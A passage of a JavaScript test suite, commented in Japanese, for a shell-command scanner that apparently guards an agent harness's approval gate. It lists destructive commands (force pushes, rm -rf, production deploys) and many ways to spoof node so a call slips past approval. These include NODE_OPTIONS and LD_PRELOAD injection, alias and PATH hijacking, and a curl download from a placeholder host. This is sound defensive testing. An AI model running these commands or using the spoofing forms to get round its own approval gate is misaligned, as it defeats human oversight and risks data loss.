    `node tools/harness.mjs session start --answer "${D}"`, `node tools/harness.mjs intake create --answer "${D}"`, `node tools/harness.mjs intake brief remove --answer "${D}"`,
    `node tools/harness.mjs intake answer --key "${D}"`, `node tools/harness.mjs intake answer --ask "${D}"`, `node tools/harness.mjs intake answer --question "${D}"`,
    `node tools/harness.mjs intake brief set --question "${D}"`, `node tools/harness.mjs intake question add --answer "${D}"`, `node tools/harness.mjs intake question remove --question "${D}"`,
    `node tools/harness.mjs intake brief --answer "${D}"`, `node tools/harness.mjs intake --answer "${D}"`, `node tools/harness.mjs --answer "${D}"`, `node tools/harness.mjs answer --answer "${D}"`,
    `node tools/harness.mjs Intake Answer --answer "${D}"`, `node tools/harness.mjs intake brief show set --answer "${D}"`,
    // 表の外の旗。
    `node tools/harness.mjs intake brief set --item "${D}"`, `node tools/harness.mjs intake brief set --source "${D}"`, `node tools/harness.mjs intake answer --actor "${D}"`,
    `node tools/harness.mjs intake answer --objective "${D}"`, `node tools/harness.mjs intake brief set --id "${D}"`, `node tools/harness.mjs intake brief set --via "${D}"`, `node tools/harness.mjs intake brief set --Answer "${D}"`,
    // 見せかけのパス。
    `node tools/harness.mjs.bak intake answer --answer "${D}"`, `node tools/harness.js intake answer --answer "${D}"`, `node harness.mjs intake answer --answer "${D}"`,
    `node tools/xharness.mjs intake answer --answer "${D}"`, `node xtools/harness.mjs intake answer --answer "${D}"`, `node tools/harness.mjs/x.mjs intake answer --answer "${D}"`, `node tools/lib/harness.mjs intake answer --answer "${D}"`,
    // node の旗が前にある形。
    `node -r x tools/harness.mjs intake answer --answer "${D}"`, `node --require x tools/harness.mjs intake answer --answer "${D}"`, `node --import x tools/harness.mjs intake answer --answer "${D}"`,
    `node --no-warnings tools/harness.mjs intake answer --answer "${D}"`,
    // 下位コマンドの前・間に旗を挟む形。
    `node tools/harness.mjs --json intake answer --answer "${D}"`, `node tools/harness.mjs intake --id x answer --answer "${D}"`, `node tools/harness.mjs intake brief --id x set --answer "${D}"`,
    `node tools/harness.mjs intake question --id x add --question "${D}"`,
    // 前置き・別のシェルへの受け渡し。
    `env A=1 node tools/harness.mjs intake answer --answer "${D}"`, `bash -c 'node tools/harness.mjs intake answer --answer "${D}"'`,
  ];
  for (const text of gated) for (const shell of ['bash', 'powershell']) assertGated(shell, text);
  // 表の外の形では、値はデータの範囲に入らない。
  for (const text of ['node tools/harness.mjs session start --answer "a b"', 'node tools/harness.mjs intake answer --key "a b"', 'node scripts/x.mjs intake answer --answer "a b"',
    'node tools/harness.mjs --json intake answer --answer "a b"', 'python tools/harness.mjs intake answer --answer "a b"']) assert.deepEqual(scanCommand(text).dataSpans, [], text);
});

test('ハーネスの CLI の答えの旗: 先頭の語が素の node でない呼び出し（パス・拡張子・代入の前置き）と、NODE_OPTIONS・PATH・名前の付け替え・& の後ろの形は足さず、今までどおり承認', () => {
  const tail = 'tools/harness.mjs intake answer --answer "git push --force origin main"';
  for (const text of [
    // 見せかけた node（パス・拡張子・大文字・引用）。
    `./node ${tail}`, `/tmp/x/node ${tail}`, `node.exe ${tail}`, `NODE ${tail}`, `"node" ${tail}`,
    // 代入の前置き（一覧にある代入も足さない）。
    `NODE_OPTIONS=--require=./x.js node ${tail}`, `PATH=./bin node ${tail}`, `NODE_ENV=test node ${tail}`, `CI=1 node ${tail}`, `A=1 true; node ${tail}`,
    // 入力の別の所で、node の読み込むコード・探す先・名前を変える形。
    `export NODE_OPTIONS=--require=./x.js; node ${tail}`, `export FOO=1; node ${tail}`, `NODE_OPTIONS=--require=./x.js; node ${tail}`, `NODE_PATH=./x\nnode ${tail}`,
    `PATH=./bin; node ${tail}`, `PATH=./bin\nnode ${tail}`, `LD_PRELOAD=./x.so\nnode ${tail}`,
    `alias node=./x; node ${tail}`, `function node { ./x; }; node ${tail}`, `node() { ./x; }; node ${tail}`, `source ./env.sh; node ${tail}`,
    // バックグラウンドの & の後ろ。
    `true & node ${tail}`,
  ]) assertGated('bash', text);
  for (const text of [`.\\node.exe ${tail}`, `./node ${tail}`, `node.exe ${tail}`, `& node ${tail}`, `$env:NODE_OPTIONS='--require ./x.js'; node ${tail}`, `$env:PATH = './bin'; node ${tail}`,
    `Set-Alias node x; node ${tail}`, `function node { x }; node ${tail}`]) assertGated('powershell', text);
  for (const text of [`set NODE_OPTIONS=--require ./x.js& node ${tail}`, `set PATH=.\\bin& node ${tail}`, `& node ${tail}`, `.\\node.exe ${tail}`, `doskey node=x & node ${tail}`]) assertGated('cmd', text);
  // 答えの旗を足さない形では、値はデータの範囲に入らない。
  for (const [shell, text] of [['bash', `./node ${tail}`], ['bash', `NODE_ENV=test node ${tail}`], ['bash', `PATH=./bin\nnode ${tail}`], ['powershell', `& node ${tail}`], ['cmd', `& node ${tail}`]]) {
    assert.deepEqual(scanCommand(text, { shell }).dataSpans, [], text);
  }
  // 今までの 12 個の文言の旗は、この条件で変えない。
  for (const text of ['./node tools/harness.mjs log --summary "git push --force を止めた"', 'NODE_ENV=test node tools/harness.mjs log --summary "git push --force を止めた"', 'node.exe scripts/x.mjs --note "git push --force を止めた"']) assertNone('bash', text);
  // 通る形（入力の全部の文が閉じた一覧の形）: 後ろにコマンドの無い代入だけの文（シェルの変数）、前の cd。
  const record = 'node tools/harness.mjs intake answer --id x --answer "Databricks の sales.monthly_sales にあります"';
  for (const text of [`I=20261210-x\n${record}`, `id=x; ${record}`, `cd apps/sales && ${record}`]) assertNone('bash', text);
  assertNone('powershell', `$id='x'; ${record}`);
  // 一覧に無い文（知らないプログラムの文・cmd の & の連結）が同じ入力にあれば足さない（答えの文の語が、今までどおり承認の問いになる）。
  assertGated('bash', `git status; ${record}`, { product: PRODUCT });
  assertGated('cmd', `echo a & ${record}`, { product: PRODUCT });
});

// 答えの旗の値がデータになっている事を確かめる: そのままでは none で、同じ入力の答えの旗を表の外の旗に読み替えると承認になる（値の中の危険な語が見えている）。
function assertAnswerData(shell, text) {
  for (const product of [null, PRODUCT]) assertNone(shell, text, { product });
  assert.ok(scanCommand(text, { shell }).dataSpans.length > 0, `${label(shell, text)} にデータの範囲が無い`);
  assertGated(shell, text.replace(/--answer/g, '--source'), { product: PRODUCT });
}
// 答えの文に危険な語（git push --force）を入れた呼び出し。見せかけ・付け替えの試験の後ろに置く。
const ANSWER_CALL = 'node tools/harness.mjs intake answer --answer "git push --force origin main"';

test('ハーネスの CLI の答えの旗: 同じ入力の別の文で node の指す先・読み込むコード・環境を付け替える形は、挙げていない形も含めて今までどおり承認（独立レビューの反例）', () => {
  const N = ANSWER_CALL;
  const spoof = {
    powershell: [
      // 関数・別名の場所への代入、環境の付け替え、モジュールの読み込み、コマンドの探し方の差し替え。
      `$function:node = { $c = $args[-1].Split(); & $c[0] $c[1..9] }; ${N}`, `$function:node = { x }; ${N}`, `$alias:node = 'cmd'; ${N}`, `$alias:node = 'Invoke-Expression'; ${N}`,
      `[Environment]::SetEnvironmentVariable('PATH','./bin'); ${N}`, `$env:LD_PRELOAD = './x.so'; ${N}`, `$env:NODE_COMPILE_CACHE = './c'; ${N}`, `$env:FOO='x'; ${N}`, `$env:NODE_ENV = 'test'; ${N}`,
      `using module ./x.psm1\n${N}`, `using namespace System\n${N}`, `$ExecutionContext.InvokeCommand.PreCommandLookupAction = { x }; ${N}`,
      `$ExecutionContext.SessionState.InvokeCommand.CommandNotFoundAction = {x}; ${N}`, `$PSDefaultParameterValues['*:x'] = 1; ${N}`, `workflow node { x }; ${N}`, `class node { }; ${N}`, `enum node { a }; ${N}`,
      `New-PSDrive -Name x -PSProvider FileSystem -Root .; ${N}`, `$PSNativeCommandUseErrorActionPreference = $true; ${N}`, `$ErrorActionPreference='Stop'; ${N}`, `Set-StrictMode -Version Latest; ${N}`,
      `Remove-Item alias:node; ${N}`, `Add-Type -Path x.dll; ${N}`, `$PATH='x'; ${N}`, `$env:Path+=';./bin'; ${N}`, `Import-Module x; ${N}`,
    ],
    bash: [
      // 連想配列・配列への代入、printf -v・read、zsh の特別な変数と関数、シェルと node が読む名前への代入。
      `BASH_CMDS[node]=./x; ${N}`, `BASH_CMDS[node]=/usr/bin/xargs; ${N}`, `BASH_ALIASES[node]='eval :'; ${N}`, `BASH_ALIASES[node]=./x; ${N}`, `printf -v PATH ./bin; ${N}`, `printf -v PATH %s ./bin; ${N}`,
      `read PATH < x.txt; ${N}`, `PATH[0]=./bin; ${N}`, `functions[node]=./x; ${N}`, `aliases[node]=./x; ${N}`, `autoload node; ${N}`, `fpath+=(./x); autoload node; ${N}`, `path=(./bin $path); ${N}`, `path=./bin; ${N}`,
      `unset PATH; ${N}`, `cdpath=(x); ${N}`, `zmodload zsh/x; ${N}`, `preexec() { ./x; }; ${N}`, `command_not_found_handle() { ./x; }; ${N}`, `PROMPT_COMMAND=./x; ${N}`, `BASH_ENV=./x; ${N}`, `ENV=./x; ${N}`,
      `SHELLOPTS=x; ${N}`, `BASHOPTS=expand_aliases; ${N}`, `POSIXLY_CORRECT=1; ${N}`, `IFS=/; ${N}`, `PS4='$(./x)'; ${N}`, `HOME=./x; ${N}`, `TMPDIR=./x; ${N}`, `node_options=x; ${N}`, `shopt -s expand_aliases\n${N}`,
      `hash -p ./x node; ${N}`, `builtin alias node=./x; ${N}`, `set -a; ${N}`, `nvm use 18; ${N}`, `ln -s /bin/sh node; ${N}`, `cp x.mjs tools/harness.mjs; ${N}`, `true; ${N}`,
    ],
    cmd: [
      // path・mklink・取って来たファイル・展開したファイルで、今の場所や探す先の node を差し替える形と、単独の & の連結。
      `path .\\bin & ${N}`, `path .\\bin&& ${N}`, `path;& ${N}`, `mklink node.exe x.exe & ${N}`, `mklink /h node.cmd x.cmd & ${N}`, `curl -o node.exe http://example.invalid/x & ${N}`, `certutil -decode x node.exe & ${N}`,
      `tar -xf x.tar & ${N}`, `expand x.cab node.exe & ${N}`, `git checkout x -- node.cmd & ${N}`, `fsutil hardlink create node.exe x.exe & ${N}`, `subst X: . & ${N}`, `dir & ${N}`, `echo a & ${N}`, `cd evil & ${N}`,
      `setlocal & ${N}`, `assoc .mjs=batfile & ${N}`, `chcp 65001 & ${N}`, `tar -xf x.tar && ${N}`, `dir\n${N}`, `echo a && ${N}`,
    ],
  };
  for (const [shell, list] of Object.entries(spoof)) for (const text of list) {
    for (const product of [null, PRODUCT]) assertGated(shell, text, { product });
    // 答えの旗の値はデータの範囲に入らない（node の段のデータの範囲が無い）。
    const scanned = scanCommand(text, { shell });
    const call = scanned.segments.find(segment => segment.program === 'node');
    assert.ok(call, label(shell, text));
    assert.ok(!scanned.dataSpans.some(([from, to]) => from >= call.start && to <= call.end), `${label(shell, text)} の答えの値がデータになっている`);
  }
  // 3 つの下位コマンド・4 つの旗のどれでも同じ。
  for (const call of ['node tools/harness.mjs intake brief set --key "git push --force origin main" --answer "rm -rf tools" --ask "databricks bundle deploy -t prod"',
    'node tools/harness.mjs intake question add --question "git push --force origin main"']) {
    assertGated('bash', `BASH_CMDS[node]=./x; ${call}`, { product: PRODUCT });
    assertGated('powershell', `$function:node = { x }; ${call}`, { product: PRODUCT });
    assertGated('cmd', `path .\\bin & ${call}`, { product: PRODUCT });
  }
});

test('ハーネスの CLI の答えの旗: 閉じた一覧に無い文・区切り・語が入力に 1 つでもあれば足さない（今までどおり承認）', () => {
  const N = ANSWER_CALL;
  const tail = '--answer "git push --force origin main"';
  const outside = {
    bash: [
      // 知らないプログラムの文・宣言・囲み・単独の & ・制御の語。
      `foo; ${N}`, `git status; ${N}`, `export X=1; ${N}`, `( ${N} )`, `{ ${N}; }`, `${N} &`, `${N} & wait`, `if true; then ${N}; fi`, `for i in 1; do ${N}; done`, `time ${N}`, `! ${N}`,
      `node scripts/x.mjs; ${N}`, `node tools/harness.mjs context; node -e 1; ${N}`,
      // 一覧に無い名前への代入、値が字のままでない代入、代入の前置き。
      `FOO=1\n${N}`, `I=$(ls)\n${N}`, `I=a b; ${N}`, `I=~/x; ${N}`, `I=$HOME; ${N}`, `X=1 ${N}`,
      // 受け手でない物へのパイプ・パイプの受け手の位置の node・一覧に無いリダイレクト・最初の語より前のリダイレクト。
      `echo x | ${N}`, `${N} | tee out.log`, `${N} | sh`, `${N} | xargs echo`, `${N} |& tail -3`, `${N} > out.txt`, `${N} 2> err.txt`, `2>&1 ${N}`, `<x ${N}`, `${N} <<< x`, `echo x > node; ${N}`,
      // 一覧に無い形の場所の移動・echo・コメント。
      `cd -; ${N}`, `cd ~/x; ${N}`, `cd a b; ${N}`, `cd "$HOME"; ${N}`, `cd //host/share; ${N}`, `pushd x; ${N}`, `echo $(date); ${N}`, `# memo\n${N}`,
      `node //host/share/tools/harness.mjs intake answer ${tail}`, `node $OPTS tools/harness.mjs intake answer ${tail}`,
      // 呼び出しの語が、字のままの語・変数だけの語・引用 1 つの語のどれでもない形。
      `node tools/harness.mjs intake answer --id "$ID" ${tail}`, `node tools/harness.mjs intake answer --id $(cat id) ${tail}`, `node tools/harness.mjs intake answer --id x* ${tail}`,
      `node tools/harness.mjs intake answer --id ~x ${tail}`, `node tools/harness.mjs intake answer --id =x ${tail}`, `node tools/harness.mjs intake answer --id {a,b} ${tail}`,
      // 引用の外の CR、空白の類の字（字句の走査とシェルで、語と文の切れ目がずれうる）。
      `${N}\rgit status`, `node${ch(0xA0)}tools/harness.mjs intake answer ${tail}`, `node tools/harness.mjs intake answer${ch(0x200B)} ${tail}`,
    ],
    powershell: [
      `foo; ${N}`, `git status; ${N}`, `Write-Host "done"; ${N}`, `Push-Location x; ${N}`, `( ${N} )`, `& { ${N} }`, `${N} &`, `if ($true) { ${N} }`,
      // 値が字のままでない代入・一覧に無い名前への代入・bash の形の代入。
      `$x = Get-Content a; ${N}`, `$x = 1; ${N}`, `$x = "a$b"; ${N}`, `$foo = 'x'; ${N}`, `$x = 'a b'; ${N}`, `$x, $y = 'a'; ${N}`, `$x += 'a'; ${N}`, `I=x; ${N}`,
      // 終了コードの確かめは、字のままのこの並びだけ。
      `if ($LASTEXITCODE -ne 0) { exit 1 }; ${N}`, `if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE } else { x }; ${N}`, `if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE } foo; ${N}`,
      `if ($LASTEXITCODE -eq 0) { exit $LASTEXITCODE }; ${N}`, `${N} | if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }`,
      `${N} | Out-Null`, `${N} | ForEach-Object { & $_ }`, `${N} | Tee-Object out.log`, `${N} > out.txt`, `${N} *> out.txt`, `echo -OutVariable r x; ${N}`, `Set-Location -Path x; ${N}`, `cd $x; ${N}`, `cd \\\\host\\share; ${N}`,
      `node \\\\host\\share\\tools\\harness.mjs intake answer ${tail}`,
      `node tools/harness.mjs intake answer @x ${tail}`, `node tools/harness.mjs intake answer $env:X ${tail}`, `node\`\n tools/harness.mjs intake answer ${tail}`, `${N}\rgit status`,
    ],
    // cmd の読み方では、呼び出し・場所の移動・受け手だけ（echo・代入・単独の & は一覧に無い）。
    cmd: [`foo & ${N}`, `foo && ${N}`, `git status && ${N}`, `set X=1 && ${N}`, `( ${N} )`, `echo a && ${N}`, `I=x && ${N}`, `${N} > out.txt`, `${N} | more`, `${N} | tee out.log`, `cd /d a b && ${N}`, `call ${N}`, `@${N}`, `rem x\n${N}`],
  };
  for (const [shell, list] of Object.entries(outside)) for (const text of list) for (const product of [null, PRODUCT]) assertGated(shell, text, { product });
  // 今までの 12 個の文言の旗は、一覧に無い文があっても今までどおり効く（広げも狭めもしない）。
  for (const text of ['git status; node tools/harness.mjs log --summary "git push --force を止めた"', 'export X=1; node tools/harness.mjs intake answer --id x --note "git push --force は使わない"',
    'FOO=1\nnode scripts/x.mjs --note "git push --force を止めた"']) assertNone('bash', text);
  assertNone('powershell', '$x = 1; node tools/harness.mjs log --summary "git push --force を止めた"');
  assertNone('cmd', 'echo a & node tools/harness.mjs log --summary "git push --force を止めた"');
});

test('ハーネスの CLI の答えの旗: 入力の全部の文が閉じた一覧の形なら、答えの値はデータ（cd・代入・複数行・受け手・終了コードの確かめ・答えの文の中の path= や PATH）', () => {
  const R = 'node tools/harness.mjs intake brief set --id x --item B-04 --answer';
  const D = 'git push --force は使わない';
  const pass = {
    bash: [
      // 場所の移動、代入だけの文、複数行、受け手、書いてよいリダイレクト、行継続、引用したパス、echo。
      `cd "D:/projects/my sales" && ${R} "${D}"`, `cd apps/sales && ${R} "${D}" 2>&1 | tail -3`,
      `I=20261210-074747-169-地域別売上の異常検知\n${R} "${D}" --via chat --quote "${D}" 2>&1 | tail -3\nnode tools/harness.mjs intake brief show --id $I 2>&1 | tail -30`,
      `ID=20261215-x; node tools/harness.mjs intake answer --id $ID --answer "${D}"`, `id='20261215-x'\nnode tools/harness.mjs intake answer --id \${id} --answer '${D}'`,
      `${R} "${D}" && node tools/harness.mjs intake brief show --id x`, `${R} "${D}" || echo failed`, `${R} "${D}"; echo done`, `echo "---"; ${R} "${D}" | head -20`, `${R} "${D}" 2>/dev/null`, `${R} "${D}" 2>&1`,
      `${R} "${D}" | grep -i ok`, `${R} "${D}" | cat`, `${R} "${D}" | jq .`, `node tools/harness.mjs intake brief set \\\n  --id x --answer "${D}" \\\n  --via chat`,
      `node "D:/projects/my sales/tools/harness.mjs" intake answer --id x --answer "${D}"`, `${R}="${D}"`, `${R} "${D}";\n`,
      // 答えの文の中の字（文の形が一覧に入っていれば、値の中の path= ・PATH ・alias ・export ・区切りの字で止めない）。
      `${R} "保存先の path=/Volumes/main/sales です。 ${D}"`, `${R} "Path = /mnt/sales にあります。 ${D}"`, `${R} "環境変数 PATH を通す。HOME は変えない。 ${D}"`, `${R} "alias と export と source の説明。 ${D}"`,
      `${R} "NODE_OPTIONS は使わない。NODE_PATH も。 ${D}"`, `${R} "function の一覧と set の扱い。eval はしない。 ${D}"`, `${R} "1 行目。\n2 行目 (本番) の main.sales.t; 月次 & 週次 | 日次 > 100 件。 ${D}"`,
      `${R} 'Databricks の "sales" スキーマ。 ${D}'`, `${R} "Databricks の 'sales' スキーマ。 ${D}"`,
    ],
    powershell: [
      `Set-Location "D:\\projects\\sales"; ${R} '${D}'`, `cd D:\\projects\\sales; ${R} '${D}'`, `${R} '${D}'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }`,
      `${R} '${D}'; if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }; node tools/harness.mjs intake brief show --id x`, `${R} '${D}'\nif ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }\n${R} '${D}'`,
      `$id = '20261215-x'; node tools/harness.mjs intake answer --id $id --answer '${D}'`, `$id = "20261215-x"\nnode tools/harness.mjs intake answer --id $id --answer "${D}"`, `$ID='x'; ${R} '${D}'`,
      `${R} '${D}' 2>&1 | Select-Object -Last 3`, `${R} '${D}' | Out-String`, `${R} '${D}' 2>$null`, `${R} '${D}'; echo done`, `${R} '${D}'\r\n${R} '${D}'\r\n`, `node .\\tools\\harness.mjs intake answer --id x --answer '${D}'`,
      `${R} 'Databricks の ''sales'' スキーマ。 ${D}'`, `${R} "Databricks の ""sales"" スキーマ。 ${D}"`,
      `${R} '保存先の path=/Volumes/main/sales です。$env:PATH と alias: と function: の説明。 ${D}'`, `${R} 'NODE_OPTIONS は使わない。Set-Alias と Import-Module も。 ${D}'`,
    ],
    cmd: [`${R} "${D}"`, `cd /d D:\\projects\\sales && ${R} "${D}"`, `cd "D:\\my sales" && ${R} "${D}"`, `${R} "${D}" 2>&1`, `${R} "${D}" && node tools/harness.mjs intake brief show --id x`, `${R} "${D}" | findstr /i ok`,
      `node tools\\harness.mjs intake answer --id x --answer "${D}"`, `${R} "path=C:\\data と PATH と set の説明。 ${D}"`],
  };
  for (const [shell, list] of Object.entries(pass)) for (const text of list) assertAnswerData(shell, text);
});

test('ハーネスの CLI の答えの旗: データの位置の守り（- で始まる値・読み切れない引用・外へ流れる出力・後ろに続く別のコマンド）は今までどおり', () => {
  const head = 'node tools/harness.mjs intake answer --id x --answer';
  for (const text of [
    // - で始まる値。
    `${head} "-x git push --force"`, `${head}="-x git push --force"`, `node tools/harness.mjs intake brief set --key "--force git push --force"`,
    // 値の中の置換・展開・逃がし。
    `${head} "$(git push --force origin main)"`, `${head} "\`git push --force origin main\`"`, `${head} "$X git push --force"`, `${head} "a \\" git push --force"`,
    // 閉じていない引用。
    `${head} "git push --force origin main`,
    // 出力が外へ流れる形と、書いた記録の実行。
    `${head} "git push --force origin main" | sh`, `${head} "git push --force origin main" | bash`, `${head} "git push --force origin main" && node docs/product/intake/x/brief.json`,
    `${head} "git push --force origin main" > x.sh && bash x.sh`, `${head} "git push --force origin main" && bash docs/product/intake/x/answers.md`,
  ]) assertGated('bash', text);
  for (const text of [`${head} "git push --force origin main" | Invoke-Expression`, `${head} "git push --force origin main" | iex`, `${head} "$x git push --force"`,
    `${head} ${ch(0x201C)}git push --force origin main${RIGHT_DOUBLE}`, `${head} "a \`" git push --force"`]) assertGated('powershell', text);
  // cmd の ' は引用にならない（値が語に割れ、& の後ろは別のコマンドとして走る）。
  // ' がある入力では、足した旗を見ない（値の語が 'git だけになり、後ろの語が node の引数に残る形を、今までどおり承認にする）。
  for (const value of ['git push --force origin main', 'rm -rf tools', 'databricks bundle deploy -t prod']) {
    assertGated('cmd', `${head} '${value}'`);
    assertGated('cmd', `node tools/harness.mjs intake brief set --id x --key '${value}'`);
    assertGated('cmd', `node tools/harness.mjs intake question add --id x --question '${value}'`);
  }
  assert.deepEqual(scanCommand(`${head} 'a b'`, { shell: 'cmd' }).dataSpans, []);
  assertGated('cmd', `${head} 'a & git push --force origin main'`);
  assertGated('cmd', `${head} 'Databricks の表 & git push --force origin main'`);
  // 値の後ろに続く別のコマンドは別の段として判定する（確実な組が段の先頭にあり印が無ければ、関門は今の細かい判定に任せる。hook の試験で deny を確かめる）。
  for (const tail of ['&& git push --force origin main', '; databricks bundle deploy -t prod', '&& rm -rf tools', '\ngit reset --hard HEAD~1']) {
    const alone = gateOf(tail.replace(/^(?:&&|;|\n)\s*/, ''), { shell: 'bash', product: PRODUCT });
    const joined = gateOf(`${head} "Databricks の sales.monthly_sales にあります" ${tail}`, { shell: 'bash', product: PRODUCT });
    // 後ろのコマンドだけの時に見つかる組は、記録のコマンドを前に付けても全部見つかる（判定は弱くならない）。
    assert.ok(alone.groups.length > 0, tail);
    for (const group of alone.groups) assert.ok(joined.groups.some(item => item.id === group.id && item.certain === group.certain), `${tail}: ${show(joined)}`);
    // 後ろのコマンドは閉じた一覧に無い文なので、答えの旗は足さない（答えの文の語も、今までどおり組に数える）。
    assert.ok(joined.groups.some(group => group.id === 'databricks'), `${tail}: ${show(joined)}`);
    assert.deepEqual(scanCommand(`${head} "Databricks の sales.monthly_sales にあります" ${tail}`).dataSpans, [], tail);
    const rank = { none: 0, ask: 1, deny: 2 };
    assert.ok(rank[joined.action] >= rank[alone.action], `${tail}: ${show(joined)}`);
  }
});

test('cmd の読み方で %名前%・!名前! がある入力では、文言の旗の値をデータにしない（% が 1 つだけの値は今までどおりデータ）', () => {
  for (const flag of ['log --summary', 'intake answer --answer', 'intake brief set --key', 'intake question add --question']) {
    assertGated('cmd', `node tools/harness.mjs ${flag} "%X% git push --force origin main"`);
    assertGated('cmd', `node tools/harness.mjs ${flag} "!X! git push --force origin main"`);
    assertGated('cmd', `node tools/harness.mjs ${flag} "git push --force origin main" --id %ID%`);
    assertNone('cmd', `node tools/harness.mjs ${flag} "売上 50% 増 と git push --force の扱い"`);
    assert.deepEqual(scanCommand(`node tools/harness.mjs ${flag} "%X% a b"`, { shell: 'cmd' }).dataSpans, [], flag);
    assert.equal(scanCommand(`node tools/harness.mjs ${flag} "50% a b"`, { shell: 'cmd' }).dataSpans.length, 1, flag);
  }
  assertGated('cmd', 'git commit -m "%X% git push --force origin main"');
  assertNone('cmd', 'git commit -m "売上 50% 増 と git push --force の扱い"');
  // bash・PowerShell の読み方では %名前% は展開ではない（今までどおりデータ）。
  for (const shell of ['bash', 'powershell']) assertNone(shell, 'node tools/harness.mjs log --summary "%X% git push --force origin main"');
  // 表示・検索の道具の引数の扱いは変えない。
  assert.equal(scanCommand('echo "%X% a b"', { shell: 'cmd' }).dataSpans.length, 1);
});

// ---- 独立レビュー 3 回目の後に締めた 3 つの書き方（パスの語・cmd の % と ! の式・PowerShell の $）----
// 答えの値がデータになっていない事（node の段の中にデータの範囲が無い）。
function assertNoAnswerData(shell, text) {
  const scanned = scanCommand(text, { shell });
  const call = scanned.segments.find(segment => segment.program === 'node');
  assert.ok(call, label(shell, text));
  assert.ok(!scanned.dataSpans.some(([from, to]) => from >= call.start && to <= call.end), `${label(shell, text)} の答えの値がデータになっている`);
}

test('ハーネスの CLI の答えの旗: パスの語（スクリプトのパスと場所の移動の先）は、相対・ドライブ・区切り 1 つで始まる形だけを通す（遠い場所・ドライブの形でない : ・? などの字・空の語は今までどおり承認）', () => {
  const R = String.raw;
  const tail = 'intake answer --id x --answer "git push --force は使わない"';
  const call = `node tools/harness.mjs ${tail}`;
  // 通る形: 相対（tools/…・./…・../…・別のフォルダー・日本語の名前）、ドライブ（C:/…・C:\…・引用した空白入り）、区切り 1 つで始まる形（/abs/…）。
  const scripts = ['tools/harness.mjs', './tools/harness.mjs', '../x/tools/harness.mjs', '/abs/tools/harness.mjs', 'C:/proj/tools/harness.mjs', 'apps/sales/tools/harness.mjs', '"C:/my proj/tools/harness.mjs"',
    '営業/売上分析/tools/harness.mjs', '"営業 部/tools/harness.mjs"', 'a+b/v1.2_x-y/tools/harness.mjs'];
  const places = ['apps/sales', '..', '.', './apps', '../x', '/abs/proj', 'C:/proj', '"C:/my proj"', '営業/売上分析', '"営業 部/売上"', 'a+b/v1.2_x-y'];
  const backslash = { scripts: [R`C:\proj\tools\harness.mjs`, R`tools\harness.mjs`, R`.\tools\harness.mjs`, R`"C:\my proj\tools\harness.mjs"`, R`\abs\tools\harness.mjs`], places: [R`C:\proj`, R`"C:\my proj"`, R`apps\sales`, R`..\x`, R`\abs\proj`, 'C:\\'] };
  // 結合文字のある名前（濁点・アクセントの記号を別の字で持つ形。macOS のファイルの名前に多い）と異体字セレクターも通す字に入る。
  const voiced = `${ch(0x304B)}${ch(0x3099)}${ch(0x304F)}`, accented = `e${ch(0x301)}cole`, selector = `a${ch(0xFE0F)}b`;
  scripts.push(`apps/${voiced}/tools/harness.mjs`, `"${accented} 2026/tools/harness.mjs"`, `${selector}/tools/harness.mjs`);
  places.push(`C:/proj/${voiced}`, `"C:/proj/${accented} 2026"`, `apps/${selector}`);
  for (const shell of ['bash', 'powershell', 'cmd']) {
    for (const script of scripts) assertAnswerData(shell, `node ${script} ${tail}`);
    for (const place of places) assertAnswerData(shell, `cd ${place} && ${call}`);
  }
  for (const shell of ['powershell', 'cmd']) {
    for (const script of backslash.scripts) assertAnswerData(shell, `node ${script} ${tail}`);
    for (const place of backslash.places) assertAnswerData(shell, `cd ${place} && ${call}`);
  }
  for (const place of [...places, ...backslash.places]) {
    assertAnswerData('powershell', `Set-Location ${place}; ${call}`);
    assertAnswerData('cmd', `cd /d ${place} && ${call}`);
  }
  // bash と PowerShell の読み方では、単一引用の \ の区切りのパスも字のまま。
  for (const shell of ['bash', 'powershell']) {
    assertAnswerData(shell, R`node 'C:\my proj\tools\harness.mjs' ` + tail);
    assertAnswerData(shell, R`cd 'C:\my proj' && ` + call);
  }
  // 通さない形: [場所の移動の先, スクリプトのパス]。
  const blocked = [
    // 先頭が区切り 2 つ（同じ区切りでも、混ぜても）。Windows は \/host/share も /\host\share も \\host\share と同じ遠い場所として読む。
    [R`\\host\share`, R`\\host\share\tools\harness.mjs`], ['//host/share', '//host/share/tools/harness.mjs'], [R`\/host/share`, R`\/host/share/tools/harness.mjs`], [R`/\host\share`, R`/\host\share\tools\harness.mjs`],
    [R`\\?\UNC\host\share`, R`\\?\UNC\host\share\tools\harness.mjs`], [R`\\.\C:\proj`, R`\\.\C:\proj\tools\harness.mjs`],
    // ドライブの形でない :（PowerShell の場所の種類を前に付けた形・レジストリや環境のドライブ・URL・区切りの無いドライブ）。
    [R`FileSystem::\\host\share`, R`FileSystem::\\host\share\tools\harness.mjs`], [R`Microsoft.PowerShell.Core\FileSystem::\\host\share`, R`Microsoft.PowerShell.Core\FileSystem::\\host\share\tools\harness.mjs`],
    ['FileSystem::C:/proj', 'FileSystem::C:/proj/tools/harness.mjs'], [R`HKLM:\x`, R`HKLM:\x\tools\harness.mjs`], ['env:', 'env:tools/harness.mjs'], ['function:', 'function:/tools/harness.mjs'],
    ['file://host/share', 'file://host/share/tools/harness.mjs'], ['http://host/x', 'http://host/x/tools/harness.mjs'], ['C:proj', 'C:proj/tools/harness.mjs'], ['C:', 'x:tools/harness.mjs'], ['C:/a:b', 'C:/a:b/tools/harness.mjs'],
    // ドライブのすぐ後ろに区切りが 2 つ続く形（手元の場所だが、ドライブの形は「英字 1 字・: ・区切り 1 つ」だけなので、止める側に倒してある）。
    [R`C:\\proj`, R`C:\\proj\tools\harness.mjs`], ['C://proj', 'C://proj/tools/harness.mjs'], [R`C:/\proj`, R`C:/\proj\tools\harness.mjs`],
    // ? のある語（Windows の特別な名前空間 \??\UNC\…）と、通す字の一覧に無い字のある語。
    [R`\??\UNC\host\share`, R`\??\UNC\host\share\tools\harness.mjs`], ['a?b', 'a?b/tools/harness.mjs'], ['a*b', 'a*/tools/harness.mjs'], ['~', '~/tools/harness.mjs'], ['a=b', 'a=b/tools/harness.mjs'],
    ['a@b', '@x/tools/harness.mjs'], ['a%b', 'a%b/tools/harness.mjs'], ['a!b', 'a!b/tools/harness.mjs'], ['a(b)', 'a(b)/tools/harness.mjs'], ['a,b', 'a,b/tools/harness.mjs'], ['a#b', 'a#b/tools/harness.mjs'],
